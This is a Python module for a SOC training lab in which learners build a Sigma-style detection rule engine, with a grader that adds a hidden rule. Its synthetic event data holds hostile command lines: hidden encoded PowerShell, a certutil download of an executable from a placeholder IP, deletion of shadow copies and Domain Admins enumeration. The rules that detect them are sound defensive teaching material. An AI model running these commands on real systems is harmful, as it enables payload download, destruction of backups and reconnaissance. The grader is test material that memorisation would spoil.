"""Case 8: Detection rules. Build a small rule engine that runs Sigma-style rules over process events."""
import json

import labkit
import logmaker as lm

NUMBER = 8
TITLE = "Detection rules"
LEVEL = "Advanced"
AFTER = "Module 15 (JSON) and Module 16 (tools)"
TEACHES = ["detection as data: rules in a file, not in code", "Sigma-style field modifiers",
           "splitting `field|modifier` keys", "`all()` and `any()`", "writing a generic engine and testing it"]
MITRE = [["T1059.001", "Command and Scripting Interpreter: PowerShell"], ["T1105", "Ingress Tool Transfer"],
         ["T1033", "System Owner/User Discovery"], ["T1204.002", "User Execution: Malicious File"]]
STORY = ("15:20. The SOC is moving its hard-coded checks into rule files that anyone on the team can write, the "
         "way Sigma rules work. You get a day of process start events from the laptops and the team's first "
         "rules. Your job is the engine: read the rules, run every rule over every event, and raise alerts. "
         "Tomorrow someone will add a rule you have never seen, and your engine must handle it without changes.")
TASK = [
    "Read rules.json. Each rule has an id, a title and a `detection` dict. Each key is a field name with an "
    "optional modifier after `|`: `image|endswith`, `command_line|contains`, `user|startswith`, or just "
    "`user` for an exact match.",
    "A value can be one text or a list of texts. With a list, the field matches if ANY of them matches.",
    "A rule matches an event when ALL its keys match. Compare without caring about upper or lower case. "
    "A missing field never matches.",
    "Read process_events.jsonl and print an alert for every (rule, event) pair that matches.",
]
OUTPUT = "One line per match, in any order:\nALERT R001 evt-0042\nALERT R003 evt-0107"
FIX_FILE = "case08_engine.py"
PASS_WORDS = "runs any rule correctly, including ones it has never seen"
STARTER = '''
# Case 8: Detection rules
# Task: a small rule engine. Read rules.json and process_events.jsonl and print
#   ALERT <rule id> <event id>
# for every rule that matches an event. Rules use keys like "image|endswith".
# Do not write the rules into your code: the check adds a new rule you have not seen.
#
# Run it yourself from the evidence folder:
#   cd soc_lab/evidence/case08
#   python3 ../../my_fixes/case08_engine.py
#
# Check it:  python3 soc_lab/lab.py check 8
#
# Write your code below this line.

'''
HINTS = [
    "Start small: a function `field_matches(actual, modifier, wanted)` that returns True or False for ONE "
    "text. Test it by hand: `field_matches(\"C:\\\\Windows\\\\System32\\\\whoami.exe\", \"endswith\", "
    "\"\\\\whoami.exe\")` should be True.",
    "Split a key with `field, _, modifier = key.partition(\"|\")`. If modifier is empty, it means exact match. "
    "To treat a single text and a list the same way, turn a text into a one-item list first "
    "(`isinstance(value, str)`).",
    "Then `rule_matches(rule, event)` is `all(...)` over the detection keys, and inside it `any(...)` over the "
    "wanted values. Lowercase both sides once. If `event.get(field)` is None, that key fails.",
    "Fuller help. Three functions: `field_matches`, `rule_matches(detection, event)` and `main()`. In main, "
    "load the rules with `json.load`, load the events with one `json.loads` per line, then two nested loops: "
    "for each event, for each rule, if `rule_matches(rule[\"detection\"], event)`: print the alert with the "
    "rule's id and the event's id. Do not name any rule id or field in your code: the engine reads them.",
]
REAL_SOC = ("Sigma (github.com/SigmaHQ/sigma) is the open standard for detection rules; tools like sigma-cli turn "
            "one rule into Splunk, Sentinel or Elastic searches. Real Sigma has more: conditions like `selection "
            "and not filter`, more modifiers (re, base64, cidr) and log source mappings. Process events like "
            "these come from Sysmon (Event ID 1) or an EDR. Your engine is the core idea in about 40 lines.")

RULES = [
    {"id": "R001", "title": "Encoded PowerShell command",
     "detection": {"image|endswith": "\\powershell.exe", "command_line|contains": ["-enc ", "-encodedcommand"]}},
    {"id": "R002", "title": "certutil used to download a file",
     "detection": {"image|endswith": "\\certutil.exe", "command_line|contains": "-urlcache"}},
    {"id": "R003", "title": "Who am I? (discovery)",
     "detection": {"image|endswith": "\\whoami.exe"}},
    {"id": "R004", "title": "Office app starts a shell",
     "detection": {"parent_image|endswith": ["\\winword.exe", "\\excel.exe"],
                   "image|endswith": ["\\cmd.exe", "\\powershell.exe"]}},
]
HIDDEN = [
    {"id": "R101", "title": "Shadow copies deleted",
     "detection": {"image|endswith": "\\vssadmin.exe", "command_line|contains": "delete shadows"}},
    {"id": "R102", "title": "Program started from a Temp folder",
     "detection": {"image|startswith": "c:\\users\\", "image|contains": "\\appdata\\local\\temp\\"}},
    {"id": "R103", "title": "Backup account runs net.exe",
     "detection": {"user": "ACME\\svc_backup", "image|endswith": ["\\net.exe", "\\net1.exe"]}},
]

SYS = "C:\\Windows\\System32\\"
NORMAL = [
    (SYS + "svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p", "C:\\Windows\\System32\\services.exe"),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "\"chrome.exe\" --type=renderer",
     "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "\"WINWORD.EXE\" /n \"Q4 plan.docx\"",
     "C:\\Windows\\explorer.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "\"EXCEL.EXE\" budget.xlsx",
     "C:\\Windows\\explorer.exe"),
    (SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Scripts\\inventory.ps1",
     SYS + "svchost.exe"),
    (SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -NoProfile",
     "C:\\Windows\\explorer.exe"),
    (SYS + "certutil.exe", "certutil -hashfile setup.msi SHA256", "C:\\Windows\\System32\\cmd.exe"),
    (SYS + "cmd.exe", "cmd.exe /c dir C:\\Users\\Public", "C:\\Windows\\explorer.exe"),
    (SYS + "notepad.exe", "notepad.exe todo.txt", "C:\\Windows\\explorer.exe"),
    (SYS + "net.exe", "net use Z: \\\\fs01\\share", "C:\\Windows\\explorer.exe"),
    (SYS + "vssadmin.exe", "vssadmin list shadows", SYS + "cmd.exe"),
]
BAD = [
    ("R001", SYS + "WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", SYS + "cmd.exe"),
    ("R001", SYS + "WindowsPowerShell\\v1.0\\POWERSHELL.EXE",
     "PowerShell -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0A", "C:\\Windows\\explorer.exe"),
    ("R002", SYS + "certutil.exe", "certutil.exe -urlcache -split -f http://198.51.100.9/a.txt a.exe", SYS + "cmd.exe"),
    ("R003", SYS + "whoami.exe", "whoami /all", SYS + "cmd.exe"),
    ("R004", SYS + "cmd.exe", "cmd.exe /c start /b payload.bat",
     "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
    ("R101", SYS + "vssadmin.exe", "vssadmin.exe Delete Shadows /all /quiet", SYS + "cmd.exe"),
    ("R102", "C:\\Users\\erin\\AppData\\Local\\Temp\\upd4t3.exe", "upd4t3.exe", "C:\\Windows\\explorer.exe"),
    ("R103", SYS + "net.exe", "net group \"Domain Admins\" /domain", SYS + "cmd.exe"),
]
USERS = ["ACME\\alice", "ACME\\bob", "ACME\\carol", "ACME\\erin", "ACME\\farah"]


def _matches(rule, event):
    """The reference engine, used to work out the expected alerts."""
    for key, wanted in rule["detection"].items():
        field, _, mod = key.partition("|")
        actual = event.get(field)
        if actual is None:
            return False
        actual = str(actual).lower()
        values = [wanted] if isinstance(wanted, str) else wanted
        test = {"": lambda w: actual == w, "contains": lambda w: w in actual,
                "startswith": actual.startswith, "endswith": actual.endswith}[mod]
        if not any(test(str(w).lower()) for w in values):
            return False
    return True


def make(folder, rng, rules):
    rows = []
    for _ in range(rng.randint(150, 260)):
        image, cmd, parent = rng.choice(NORMAL)
        rows.append((rng.randint(0, 6800), image, cmd, parent, rng.choice(USERS)))
    for rid, image, cmd, parent in BAD:
        for _ in range(rng.randint(1, 2)):
            user = "ACME\\svc_backup" if rid == "R103" else rng.choice(USERS)
            rows.append((rng.randint(0, 6800), image, cmd, parent, user))
    # decoy: the backup account running something harmless
    rows.append((rng.randint(0, 6800), SYS + "robocopy.exe", "robocopy D:\\data \\\\nas\\backup /mir",
                 SYS + "svchost.exe", "ACME\\svc_backup"))
    rows.sort()
    events = []
    for n, (sec, image, cmd, parent, user) in enumerate(rows, 1):
        ev = {"id": "evt-%04d" % n, "time": lm.at(sec).strftime("%Y-%m-%dT%H:%M:%SZ"),
              "host": "LAPTOP-%02d" % rng.randint(1, 40), "user": user, "image": image,
              "command_line": cmd, "parent_image": parent}
        if rng.random() < 0.05:
            del ev["parent_image"]  # some sensors miss the parent
        events.append(ev)
    labkit.write_lines(folder / "process_events.jsonl", [json.dumps(e) for e in events])
    (folder / "rules.json").write_text(json.dumps(rules, indent=2) + "\n", encoding="utf-8")
    want = {"ALERT %s %s" % (r["id"], e["id"]) for r in rules for e in events if _matches(r, e)}
    return want


def attack(folder, rng):
    make(folder, rng, RULES)
    return ["Ran encoded PowerShell, downloaded a tool with certutil, checked who I am,",
            "and opened a booby-trapped Word document on a few laptops.",
            "Also did a few things your current rules do not cover. Yet."]


def check(fix, rng):
    work = labkit.temp_workdir()
    new_rule = rng.choice(HIDDEN)
    want = make(work, rng, RULES + [new_rule])
    run = labkit.run_user(fix, work)
    problem = run.problem()
    if problem:
        return False, [problem]
    got = labkit.answer_lines(run, ("ALERT",))
    got = ["ALERT " + " ".join(g.split()[1:3]) for g in got if len(g.split()) >= 3]
    if not got:
        return False, ["No lines like `ALERT R001 evt-0042` were printed. Check the format."]
    ok, msgs = labkit.compare_sets(got, want, "alerts")
    msgs.insert(0, "The check added a rule you have not seen: %s \"%s\"." % (new_rule["id"], new_rule["title"]))
    if not ok:
        missed_new = [w for w in want - set(got) if w.split()[1] == new_rule["id"]]
        if missed_new:
            msgs.append("The new rule %s found nothing in your engine. Does your code handle `%s`?"
                        % (new_rule["id"], "`, `".join(new_rule["detection"])))
        msgs.append("Check upper and lower case, lists of values, and events with a missing field.")
    return ok, msgs
